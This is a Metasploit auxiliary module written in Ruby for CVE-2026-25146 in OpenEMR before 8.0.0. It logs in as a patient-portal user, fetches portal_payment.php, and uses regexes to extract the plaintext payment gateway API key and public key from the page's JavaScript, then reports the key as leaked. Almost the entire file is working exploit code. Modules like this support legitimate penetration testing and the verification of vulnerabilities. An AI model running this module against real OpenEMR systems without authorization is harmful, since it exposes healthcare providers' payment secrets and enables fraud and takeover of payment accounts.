##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Patient Portal gateway_api_key Disclosure',
        'Description' => %q{
          Information disclosure (CWE-200) in OpenEMR prior to 8.0.0. The patient portal payment
          page (portal/portal_payment.php) renders the decrypted payment gateway secret directly
          into client-side JavaScript: "var apiKey = <?php echo json_encode(decryptStandard(
          $GLOBALS['gateway_api_key'])); ?>;". Any authenticated portal patient can therefore read
          the plaintext payment gateway API key (and public key) from the page source, enabling
          fraud or payment-account takeover. This module logs in as a portal patient and extracts
          the apiKey value from the payment page. Read-only.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-25146']],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('USERNAME', [true, 'Portal login username', '']),
        OptString.new('PASSWORD', [true, 'Portal password', '']),
        OptString.new('EMAIL', [true, 'Portal patient email (sign-in email, if enforced)', '']),
        OptString.new('MARKER', [false, 'Optional expected gateway key value to assert disclosure', ''])
      ]
    )
  end

  def merge_cookies(jar, res)
    res.get_cookies.to_s.split(';').each do |kv|
      k, v = kv.strip.split('=', 2)
      jar[k] = v if k && !k.empty? && !v.nil?
    end
    jar
  end

  def jar_str(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  def portal_login
    jar = {}
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'index.php'),
                           'vars_get' => { 'site' => datastore['SITE'] })
    return nil unless res

    merge_cookies(jar, res)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'get_patient_info.php'),
      'cookie' => jar_str(jar),
      'vars_post' => { 'uname' => datastore['USERNAME'], 'pass' => datastore['PASSWORD'],
                       'passaddon' => datastore['EMAIL'], 'languageChoice' => '1' }
    )
    return nil unless res

    if res.headers['Location'].to_s.include?('&w')
      print_error("Portal login failed (#{res.headers['Location'].to_s.split('index.php').last})")
      return nil
    end
    merge_cookies(jar, res)
    print_good('Portal login successful')
    jar_str(jar)
  end

  def run
    cookie = portal_login
    return if cookie.nil?

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'portal_payment.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    unless res
      print_error('No response from portal_payment.php')
      return
    end

    body = res.body.to_s
    m = body.match(/var apiKey = (.*?);/)
    apikey = m ? m[1].strip : nil
    pubm = body.match(/var publicKey = (.*?);/)

    print_status("GET portal_payment.php as portal '#{datastore['USERNAME']}' -> HTTP #{res.code}")
    print_status("apiKey rendered in page = #{apikey.inspect}")
    print_status("publicKey rendered = #{pubm ? pubm[1].strip : 'n/a'}")

    leaked = !apikey.nil? && !['false', '""', "''", 'null', ''].include?(apikey)
    marker_ok = datastore['MARKER'].to_s.empty? ? nil : body.include?(datastore['MARKER'])

    confirmed = marker_ok.nil? ? leaked : marker_ok
    if confirmed
      print_good('CVE-2026-25146 confirmed - the payment gateway secret (gateway_api_key) is ' \
                 'disclosed in plaintext to the portal patient in the page JavaScript. CWE-200.')
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'portal_payment.php gateway_api_key plaintext disclosure')
    else
      print_error('Not confirmed (apiKey empty/false - no gateway key configured on target)')
    end
  end
end
